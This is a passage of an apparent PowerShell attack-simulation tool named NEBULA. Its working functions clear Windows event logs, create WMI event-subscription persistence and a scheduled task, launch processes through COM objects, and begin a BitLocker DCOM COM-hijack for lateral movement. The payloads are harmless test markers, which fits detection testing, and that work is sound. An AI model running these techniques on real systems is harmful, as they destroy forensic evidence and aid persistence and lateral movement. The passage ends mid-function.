        } elseif ($option -eq "2" -or $option -eq "3") {
            $action = if ($option -eq "2") { "REBOOT" } else { "SHUTDOWN" }
            Write-Host ""
            Write-Host "  [!!!] WARNING: This will $action the system!" -ForegroundColor Red
            Write-Host "  Type '$action' to confirm: " -NoNewline -ForegroundColor Yellow
            $confirm = Read-Host
            if ($confirm -eq $action) {
                Write-Host "  [*] Initiating $action in 60 seconds..." -ForegroundColor Yellow
                Write-Host "  [*] Cancel with: shutdown /a" -ForegroundColor Cyan
                $flags = if ($option -eq "2") { 6 } else { 5 } # 6=Forced reboot, 5=Forced shutdown
                $result = $os.Win32Shutdown($flags)
                if ($result -eq 0) {
                    Write-Host "  [+] $action initiated" -ForegroundColor Green
                    Log-TestResult -TestName "Win32_OperatingSystem $action" -Status "SUCCESS" -Details "$action scheduled" -Technique "Win32_OperatingSystem"
                } else {
                    Write-Host "  [-] Failed with code: $result" -ForegroundColor Red
                }
            }
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "Win32_OperatingSystem" -Status "ERROR" -Details $_.Exception.Message -Technique "Win32_OperatingSystem"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-WMIRegistry {
    Write-Host ""
    Write-Host "  [*] StdRegProv - Remote Registry Manipulation via WMI" -ForegroundColor Yellow
    Write-Host "  [*] This can read/write registry on local or remote systems" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Options:" -ForegroundColor Cyan
    Write-Host "    1. Read registry key" -ForegroundColor Gray
    Write-Host "    2. Create test registry key" -ForegroundColor Gray
    Write-Host "    3. Delete test registry key" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  Select option (1-3): " -NoNewline -ForegroundColor Yellow
    $option = Read-Host
    
    try {
        $HKLM = 2147483650
        $HKCU = 2147483649
        $reg = [wmiclass]"\\.\root\default:StdRegProv"
        
        if ($option -eq "1") {
            Write-Host ""
            Write-Host "  [*] Reading registry via WMI..." -ForegroundColor Yellow
            $key = "SOFTWARE\Microsoft\Windows\CurrentVersion"
            $result = $reg.EnumKey($HKLM, $key)
            Write-Host "  [+] Subkeys in HKLM\$key (first 10):" -ForegroundColor Green
            $result.sNames | Select-Object -First 10 | ForEach-Object { Write-Host "    $_" -ForegroundColor Gray }
            Log-TestResult -TestName "StdRegProv Read" -Status "SUCCESS" -Details "Read registry" -Technique "StdRegProv"
        } elseif ($option -eq "2") {
            Write-Host ""
            Write-Host "  [*] Creating test registry key via WMI..." -ForegroundColor Yellow
            $testKey = "SOFTWARE\NEBULA_Test"
            $result = $reg.CreateKey($HKCU, $testKey)
            if ($result.ReturnValue -eq 0) {
                Write-Host "  [+] Created: HKCU\$testKey" -ForegroundColor Green
                $reg.SetStringValue($HKCU, $testKey, "TestValue", "NEBULA was here")
                Write-Host "  [+] Set value: TestValue = 'NEBULA was here'" -ForegroundColor Green
                Log-TestResult -TestName "StdRegProv Create" -Status "SUCCESS" -Details "Created: $testKey" -Technique "StdRegProv"
            }
        } elseif ($option -eq "3") {
            Write-Host ""
            Write-Host "  [*] Deleting test registry key..." -ForegroundColor Yellow
            $testKey = "SOFTWARE\NEBULA_Test"
            $result = $reg.DeleteKey($HKCU, $testKey)
            if ($result.ReturnValue -eq 0) {
                Write-Host "  [+] Deleted: HKCU\$testKey" -ForegroundColor Green
                Log-TestResult -TestName "StdRegProv Delete" -Status "SUCCESS" -Details "Deleted: $testKey" -Technique "StdRegProv"
            }
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "StdRegProv" -Status "ERROR" -Details $_.Exception.Message -Technique "StdRegProv"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-WMIClearLogs {
    Write-Host ""
    Write-Host "  [!] NTEventLogFile - Clear Event Logs (Anti-Forensics!)" -ForegroundColor Red
    Write-Host "  [*] Used by attackers to cover their tracks" -ForegroundColor Yellow
    Write-Host ""
    Write-Host "  Options:" -ForegroundColor Cyan
    Write-Host "    1. List available event logs" -ForegroundColor Gray
    Write-Host "    2. Clear specific log (DESTRUCTIVE!)" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  Select option (1-2): " -NoNewline -ForegroundColor Yellow
    $option = Read-Host
    
    try {
        if ($option -eq "1") {
            Write-Host ""
            Write-Host "  [*] Enumerating event logs via WMI..." -ForegroundColor Yellow
            $logs = Get-WmiObject -Class Win32_NTEventLogFile | Select-Object LogfileName, NumberOfRecords, FileSize
            Write-Host "  [+] Event logs:" -ForegroundColor Green
            $logs | Format-Table -AutoSize | Out-String | Write-Host -ForegroundColor Gray
            Log-TestResult -TestName "NTEventLogFile List" -Status "SUCCESS" -Details "Listed logs" -Technique "NTEventLogFile"
        } elseif ($option -eq "2") {
            Write-Host ""
            Write-Host "  Available logs: Application, Security, System" -ForegroundColor Cyan
            Write-Host "  Enter log name to clear: " -NoNewline -ForegroundColor Yellow
            $logName = Read-Host
            Write-Host ""
            Write-Host "  [!!!] WARNING: This will CLEAR the $logName event log!" -ForegroundColor Red
            Write-Host "  [!!!] This is used by attackers for anti-forensics!" -ForegroundColor Red
            Write-Host ""
            Write-Host "  Type 'CLEAR' to confirm: " -NoNewline -ForegroundColor Yellow
            $confirm = Read-Host
            if ($confirm -eq "CLEAR") {
                $log = Get-WmiObject -Class Win32_NTEventLogFile -Filter "LogfileName='$logName'"
                if ($log) {
                    $result = $log.ClearEventLog()
                    if ($result.ReturnValue -eq 0) {
                        Write-Host "  [+] Event log cleared: $logName" -ForegroundColor Green
                        Log-TestResult -TestName "NTEventLogFile Clear" -Status "SUCCESS" -Details "Cleared: $logName" -Technique "NTEventLogFile"
                    } else {
                        Write-Host "  [-] Failed with code: $($result.ReturnValue)" -ForegroundColor Red
                    }
                }
            }
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "NTEventLogFile" -Status "ERROR" -Details $_.Exception.Message -Technique "NTEventLogFile"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-WMIActiveScript {
    Write-Host ""
    Write-Host "  [*] ActiveScriptEventConsumer - VBScript/JScript WMI Persistence" -ForegroundColor Yellow
    Write-Host "  [*] Alternative to CommandLineEventConsumer" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  [!] This will create a WMI event subscription using VBScript" -ForegroundColor Yellow
    Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
    $confirm = Read-Host
    
    if ($confirm -ne "Y") {
        Write-Host "  [-] Cancelled" -ForegroundColor Gray
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Creating ActiveScriptEventConsumer..." -ForegroundColor Yellow
    
    try {
        $filterName = "NEBULA_ActiveScript_Filter"
        $consumerName = "NEBULA_ActiveScript_Consumer"
        
        # Remove existing
        Get-WmiObject -Namespace root\subscription -Class __EventFilter | Where-Object {$_.Name -eq $filterName} | Remove-WmiObject
        Get-WmiObject -Namespace root\subscription -Class ActiveScriptEventConsumer | Where-Object {$_.Name -eq $consumerName} | Remove-WmiObject
        Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding | Where-Object {$_.Filter.Name -eq $filterName} | Remove-WmiObject
        
        # Create filter (triggers every 60 seconds for demo)
        $filter = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{
            Name = $filterName
            EventNamespace = "root\cimv2"
            QueryLanguage = "WQL"
            Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
        }
        
        # Create ActiveScriptEventConsumer with VBScript
        $vbscript = 'CreateObject("WScript.Shell").Popup "NEBULA ActiveScript Test", 3, "WMI Event", 64'
        $consumer = Set-WmiInstance -Namespace root\subscription -Class ActiveScriptEventConsumer -Arguments @{
            Name = $consumerName
            ScriptingEngine = "VBScript"
            ScriptText = $vbscript
        }
        
        # Bind them
        Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{
            Filter = $filter
            Consumer = $consumer
        }
        
        Write-Host "  [+] SUCCESS! ActiveScriptEventConsumer created" -ForegroundColor Green
        Write-Host "  [*] Will show popup every 60 seconds" -ForegroundColor Cyan
        Write-Host "  [*] Uses VBScript instead of command line" -ForegroundColor Gray
        Write-Host ""
        Write-Host "  [!] To remove:" -ForegroundColor Yellow
        Write-Host "      Get-WmiObject -Namespace root\subscription -Class __EventFilter | Where Name -eq '$filterName' | Remove-WmiObject" -ForegroundColor Gray
        Write-Host "      Get-WmiObject -Namespace root\subscription -Class ActiveScriptEventConsumer | Where Name -eq '$consumerName' | Remove-WmiObject" -ForegroundColor Gray
        
        Log-TestResult -TestName "ActiveScriptEventConsumer" -Status "SUCCESS" -Details "Created VBScript consumer" -Technique "ActiveScriptEventConsumer"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "ActiveScriptEventConsumer" -Status "ERROR" -Details $_.Exception.Message -Technique "ActiveScriptEventConsumer"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-CustomWMIQuery {
    Write-Host ""
    Write-Host "  Enter WMI Query (e.g., SELECT * FROM Win32_Process): " -ForegroundColor Yellow
    $query = Read-Host
    
    if ([string]::IsNullOrWhiteSpace($query)) {
        Write-Host "  [-] No query provided." -ForegroundColor Red
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Executing query..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $results = Get-WmiObject -Query $query
        Write-Host "  [+] Results: $($results.Count) objects returned" -ForegroundColor Green
        Write-Host ""
        
        $results | Select-Object -First 5 | Format-Table -AutoSize | Out-String | ForEach-Object {
            Write-Host $_ -ForegroundColor Gray
        }
        
        Log-TestResult -TestName "Custom WMI Query" -Status "SUCCESS" -Details "Query: $query, Results: $($results.Count)" -Technique "WMI Query"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "Custom WMI Query" -Status "ERROR" -Details $_.Exception.Message -Technique "WMI Query"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

# ============================================================================
# COM TECHNIQUES
# ============================================================================

function Invoke-COMWScriptShell {
    Write-Host ""
    Write-Host "  [*] Executing calc.exe via WScript.Shell..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $wshell = New-Object -ComObject WScript.Shell
        $result = $wshell.Run("calc.exe", 1, $false)
        Write-Host "  [+] SUCCESS! Calc.exe launched via WScript.Shell" -ForegroundColor Green
        Write-Host "  [*] Command: `$wsh.Run('calc.exe', 1, `$false)" -ForegroundColor Cyan
        Log-TestResult -TestName "COM WScript.Shell" -Status "SUCCESS" -Details "Executed calc.exe" -Technique "WScript.Shell.Run"
        
        # Cleanup
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($wshell) | Out-Null
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM WScript.Shell" -Status "ERROR" -Details $_.Exception.Message -Technique "WScript.Shell.Run"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMShellApplication {
    Write-Host ""
    Write-Host "  [*] Executing calc.exe via Shell.Application..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $shell = New-Object -ComObject Shell.Application
        $shell.ShellExecute("calc.exe", "", "", "open", 1)
        Write-Host "  [+] SUCCESS! Calc.exe launched via Shell.Application" -ForegroundColor Green
        Write-Host "  [*] Command: `$shell.ShellExecute('calc.exe', '', '', 'open', 1)" -ForegroundColor Cyan
        Log-TestResult -TestName "COM Shell.Application" -Status "SUCCESS" -Details "Executed calc.exe" -Technique "Shell.Application.ShellExecute"
        
        # Cleanup
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($shell) | Out-Null
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM Shell.Application" -Status "ERROR" -Details $_.Exception.Message -Technique "Shell.Application.ShellExecute"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMMMC20 {
    Write-Host ""
    Write-Host "  [*] Testing MMC20.Application COM object..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $mmc = New-Object -ComObject MMC20.Application
        Write-Host "  [+] SUCCESS! MMC20.Application object created." -ForegroundColor Green
        Write-Host "  [*] This object can be used for various execution techniques." -ForegroundColor Cyan
        Log-TestResult -TestName "COM MMC20.Application" -Status "SUCCESS" -Details "Object created successfully" -Technique "MMC20.Application"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM MMC20.Application" -Status "ERROR" -Details $_.Exception.Message -Technique "MMC20.Application"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMExcel {
    Write-Host ""
    Write-Host "  [*] Testing Excel.Application COM object..." -ForegroundColor Yellow
    Write-Host "  [!] This requires Microsoft Excel to be installed." -ForegroundColor Magenta
    Write-Host ""
    
    try {
        $excel = New-Object -ComObject Excel.Application
        $excel.Visible = $false
        Write-Host "  [+] SUCCESS! Excel.Application object created." -ForegroundColor Green
        Write-Host "  [*] This can be used for DDE and macro-based execution." -ForegroundColor Cyan
        $excel.Quit()
        Log-TestResult -TestName "COM Excel.Application" -Status "SUCCESS" -Details "Object created successfully" -Technique "Excel.Application"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM Excel.Application" -Status "ERROR" -Details $_.Exception.Message -Technique "Excel.Application"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMScheduleService {
    Write-Host ""
    Write-Host "  [*] Creating test scheduled task via COM..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $service = New-Object -ComObject Schedule.Service
        $service.Connect()
        
        $taskName = "NEBULA_Test_Task"
        $folder = $service.GetFolder("\")
        
        # Check if task already exists and delete it
        try {
            $existingTask = $folder.GetTask($taskName)
            $folder.DeleteTask($taskName, 0)
            Write-Host "  [*] Removed existing test task" -ForegroundColor Gray
        } catch {}
        
        # Create new task
        $taskDef = $service.NewTask(0)
        $taskDef.RegistrationInfo.Description = "NEBULA Atomic Test - Safe to delete"
        
        # Create trigger (daily at current time + 1 hour)
        $trigger = $taskDef.Triggers.Create(2) # Daily trigger
        $trigger.StartBoundary = (Get-Date).AddHours(1).ToString("yyyy-MM-ddTHH:mm:ss")
        $trigger.Enabled = $true
        
        # Create action (run calc)
        $action = $taskDef.Actions.Create(0)
        $action.Path = "calc.exe"
        
        # Register the task
        $folder.RegisterTaskDefinition($taskName, $taskDef, 6, $null, $null, 3) | Out-Null
        
        Write-Host "  [+] SUCCESS! Created scheduled task '$taskName'" -ForegroundColor Green
        Write-Host "  [*] Task will execute calc.exe" -ForegroundColor Cyan
        Write-Host "  [*] Scheduled for: $($trigger.StartBoundary)" -ForegroundColor Gray
        Write-Host ""
        Write-Host "  [!] To remove: schtasks /delete /tn $taskName /f" -ForegroundColor Yellow
        
        Log-TestResult -TestName "COM Schedule.Service" -Status "SUCCESS" -Details "Created task: $taskName" -Technique "Schedule.Service"
        
        # Cleanup
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($service) | Out-Null
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM Schedule.Service" -Status "ERROR" -Details $_.Exception.Message -Technique "Schedule.Service"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMScriptletTypeLib {
    Write-Host ""
    Write-Host "  [*] Testing Scriptlet.TypeLib COM object..." -ForegroundColor Yellow
    Write-Host "  [!] This technique can execute remote SCT files." -ForegroundColor Magenta
    Write-Host ""
    
    try {
        $scriptlet = New-Object -ComObject Scriptlet.TypeLib
        Write-Host "  [+] SUCCESS! Scriptlet.TypeLib object created." -ForegroundColor Green
        Write-Host "  [*] This can load remote .sct files for execution." -ForegroundColor Cyan
        Log-TestResult -TestName "COM Scriptlet.TypeLib" -Status "SUCCESS" -Details "Object created successfully" -Technique "Scriptlet.TypeLib"
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($scriptlet) | Out-Null
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM Scriptlet.TypeLib" -Status "ERROR" -Details $_.Exception.Message -Technique "Scriptlet.TypeLib"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMWScriptNetwork {
    Write-Host ""
    Write-Host "  [*] Testing WScript.Network COM object..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $network = New-Object -ComObject WScript.Network
        $computerName = $network.ComputerName
        $userName = $network.UserName
        $userDomain = $network.UserDomain
        
        Write-Host "  [+] SUCCESS! WScript.Network object created" -ForegroundColor Green
        Write-Host "  [*] Computer Name: $computerName" -ForegroundColor Cyan
        Write-Host "  [*] User Name: $userName" -ForegroundColor Cyan
        Write-Host "  [*] Domain: $userDomain" -ForegroundColor Cyan
        Write-Host ""
        Write-Host "  [*] This COM can map drives, add printers, enumerate network" -ForegroundColor Gray
        
        Log-TestResult -TestName "COM WScript.Network" -Status "SUCCESS" -Details "User: $userDomain\$userName" -Technique "WScript.Network"
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($network) | Out-Null
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM WScript.Network" -Status "ERROR" -Details $_.Exception.Message -Technique "WScript.Network"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMOutlook {
    Write-Host ""
    Write-Host "  [*] Testing Outlook.Application COM object..." -ForegroundColor Yellow
    Write-Host "  [!] This requires Microsoft Outlook to be installed." -ForegroundColor Magenta
    Write-Host ""
    
    try {
        $outlook = New-Object -ComObject Outlook.Application
        Write-Host "  [+] SUCCESS! Outlook.Application object created" -ForegroundColor Green
        Write-Host "  [*] This can send emails, execute VBA, create rules" -ForegroundColor Cyan
        Write-Host "  [*] Often used for phishing and lateral movement" -ForegroundColor Gray
        
        # Get version
        try {
            $version = $outlook.Version
            Write-Host "  [*] Outlook Version: $version" -ForegroundColor Gray
        } catch {}
        
        Log-TestResult -TestName "COM Outlook.Application" -Status "SUCCESS" -Details "Object created successfully" -Technique "Outlook.Application"
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($outlook) | Out-Null
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Write-Host "  [*] Outlook may not be installed" -ForegroundColor Gray
        Log-TestResult -TestName "COM Outlook.Application" -Status "ERROR" -Details $_.Exception.Message -Technique "Outlook.Application"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMExcel {
    Write-Host ""
    Write-Host "  [*] Testing Excel.Application COM object..." -ForegroundColor Yellow
    Write-Host "  [!] This requires Microsoft Excel to be installed." -ForegroundColor Magenta
    Write-Host ""
    
    try {
        $excel = New-Object -ComObject Excel.Application
        $excel.Visible = $false
        $excel.DisplayAlerts = $false
        
        Write-Host "  [+] SUCCESS! Excel.Application object created" -ForegroundColor Green
        Write-Host "  [*] This can execute macros, DDE, and DCOM attacks" -ForegroundColor Cyan
        
        # Get version
        try {
            $version = $excel.Version
            Write-Host "  [*] Excel Version: $version" -ForegroundColor Gray
        } catch {}
        
        $excel.Quit()
        Log-TestResult -TestName "COM Excel.Application" -Status "SUCCESS" -Details "Object created successfully" -Technique "Excel.Application"
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($excel) | Out-Null
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Write-Host "  [*] Excel may not be installed" -ForegroundColor Gray
        Log-TestResult -TestName "COM Excel.Application" -Status "ERROR" -Details $_.Exception.Message -Technique "Excel.Application"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMMMC20 {
    Write-Host ""
    Write-Host "  [*] Testing MMC20.Application.Document.ActiveView..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $mmc = New-Object -ComObject MMC20.Application
        $mmc.Load("$env:SystemRoot\System32\eventvwr.msc")
        
        Write-Host "  [+] SUCCESS! MMC20.Application object created" -ForegroundColor Green
        Write-Host "  [*] Loaded Event Viewer MMC snap-in" -ForegroundColor Cyan
        Write-Host "  [*] This can be used for various MMC-based execution" -ForegroundColor Gray
        
        # Execute via MMC (demo)
        Write-Host ""
        Write-Host "  [*] MMC can execute via Document.ActiveView.ExecuteShellCommand" -ForegroundColor Cyan
        
        Log-TestResult -TestName "COM MMC20.Application" -Status "SUCCESS" -Details "Object created, loaded eventvwr.msc" -Technique "MMC20.Application"
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($mmc) | Out-Null
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM MMC20.Application" -Status "ERROR" -Details $_.Exception.Message -Technique "MMC20.Application"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMShellWindows {
    Write-Host ""
    Write-Host "  [*] Testing ShellWindows COM object..." -ForegroundColor Yellow
    Write-Host "  [*] This enumerates all open Windows Explorer windows" -ForegroundColor Cyan
    Write-Host ""
    
    try {
        $shellWindows = New-Object -ComObject Shell.Application
        $windows = $shellWindows.Windows()
        
        Write-Host "  [+] SUCCESS! ShellWindows enumerated" -ForegroundColor Green
        Write-Host "  [*] Found $($windows.Count) Explorer windows" -ForegroundColor Cyan
        
        if ($windows.Count -gt 0) {
            Write-Host ""
            Write-Host "  [*] Example: Accessing first window..." -ForegroundColor Yellow
            $firstWindow = $windows.Item(0)
            try {
                Write-Host "  [*] Location: $($firstWindow.LocationURL)" -ForegroundColor Gray
                Write-Host "  [*] This can be used for navigation and execution" -ForegroundColor Gray
            } catch {}
        }
        
        Log-TestResult -TestName "COM ShellWindows" -Status "SUCCESS" -Details "Enumerated $($windows.Count) windows" -Technique "Shell.Application.Windows"
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($shellWindows) | Out-Null
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM ShellWindows" -Status "ERROR" -Details $_.Exception.Message -Technique "Shell.Application.Windows"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMHtmlFile {
    Write-Host ""
    Write-Host "  [*] Testing htmlfile COM object (MSHTA technique)..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $html = New-Object -ComObject htmlfile
        Write-Host "  [+] SUCCESS! htmlfile COM object created" -ForegroundColor Green
        Write-Host "  [*] This is the COM behind MSHTA.exe" -ForegroundColor Cyan
        Write-Host ""
        
        # Demo script execution
        Write-Host "  [*] Example usage:" -ForegroundColor Gray
        Write-Host "      `$html = New-Object -ComObject htmlfile" -ForegroundColor DarkGray
        Write-Host "      `$html.parentWindow.execScript('calc.exe', 'vbscript')" -ForegroundColor DarkGray
        
        Log-TestResult -TestName "COM htmlfile" -Status "SUCCESS" -Details "MSHTA COM object" -Technique "htmlfile"
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($html) | Out-Null
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM htmlfile" -Status "ERROR" -Details $_.Exception.Message -Technique "htmlfile"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMWbemScripting {
    Write-Host ""
    Write-Host "  [*] Testing WbemScripting.SWbemLocator (WMI via COM)..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $locator = New-Object -ComObject WbemScripting.SWbemLocator
        $wmi = $locator.ConnectServer(".", "root\cimv2")
        
        Write-Host "  [+] SUCCESS! Connected to WMI via COM" -ForegroundColor Green
        Write-Host "  [*] This is WMI accessed through COM instead of cmdlets" -ForegroundColor Cyan
        
        # Execute process via WMI COM
        Write-Host ""
        Write-Host "  [*] Executing calc.exe via WMI COM..." -ForegroundColor Yellow
        $process = $wmi.Get("Win32_Process")
        $result = $process.Create("calc.exe")
        
        if ($result.ReturnValue -eq 0) {
            Write-Host "  [+] Calc.exe launched! PID: $($result.ProcessId)" -ForegroundColor Green
            Log-TestResult -TestName "COM WbemScripting" -Status "SUCCESS" -Details "Executed calc.exe via WMI COM, PID: $($result.ProcessId)" -Technique "WbemScripting.SWbemLocator"
        } else {
            Write-Host "  [-] Execution failed with code: $($result.ReturnValue)" -ForegroundColor Red
            Log-TestResult -TestName "COM WbemScripting" -Status "FAILED" -Details "Return code: $($result.ReturnValue)" -Technique "WbemScripting.SWbemLocator"
        }
        
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($wmi) | Out-Null
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($locator) | Out-Null
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM WbemScripting" -Status "ERROR" -Details $_.Exception.Message -Technique "WbemScripting.SWbemLocator"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMBitLockerMove {
    Write-Host ""
    Write-Host "  [*] BitlockMove - BitLocker DCOM/COM Hijacking" -ForegroundColor Yellow
    Write-Host "  [*] NEW technique (Nov 2025) for lateral movement" -ForegroundColor Cyan
    Write-Host "  [*] Reference: https://meterpreter.org/bitlockmove-new-poc-for-covert-lateral-movement-via-bitlocker-dcom-hijacking/" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  This technique:" -ForegroundColor Cyan
    Write-Host "    1. Uses CLSID ab93b6f1-be76-4185-a488-a9001b105b94 (BDEUILauncher)" -ForegroundColor Gray
    Write-Host "    2. Spawns BaaUpdate.exe in logged-in user context" -ForegroundColor Gray
    Write-Host "    3. BaaUpdate.exe is vulnerable to COM Hijacking" -ForegroundColor Gray
    Write-Host "    4. Hijacks CLSID A7A63E5C-3877-4840-8727-C1EA9D7A4D50" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  [*] Testing BDEUILauncher access..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        # Try to create the BDEUILauncher COM object
        $type = [Type]::GetTypeFromCLSID("ab93b6f1-be76-4185-a488-a9001b105b94")
        if ($type) {
            Write-Host "  [+] SUCCESS! BDEUILauncher CLSID accessible" -ForegroundColor Green
            Write-Host "  [*] CLSID: ab93b6f1-be76-4185-a488-a9001b105b94" -ForegroundColor Cyan
            
            # Check if BaaUpdate.exe exists
            $baaUpdate = "$env:SystemRoot\System32\BaaUpdate.exe"
            if (Test-Path $baaUpdate) {
                Write-Host "  [+] BaaUpdate.exe found: $baaUpdate" -ForegroundColor Green
                
                # Check for the hijackable CLSID in registry
                $hijackCLSID = "A7A63E5C-3877-4840-8727-C1EA9D7A4D50"
                $clsidPath = "HKCU:\Software\Classes\CLSID\$hijackCLSID"
                
                Write-Host ""
                Write-Host "  [*] Creating test COM hijack for lateral movement demo..." -ForegroundColor Yellow
                Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
                $confirm = Read-Host
                
                if ($confirm -eq "Y") {
                    # Create the hijack registry entry (test only)
                    if (Test-Path $clsidPath) {
                        Remove-Item -Path $clsidPath -Recurse -Force
                    }
                    
                    New-Item -Path $clsidPath -Force | Out-Null
                    Set-ItemProperty -Path $clsidPath -Name "(Default)" -Value "NEBULA BitlockMove Test"
                    
                    $inprocPath = "$clsidPath\InprocServer32"
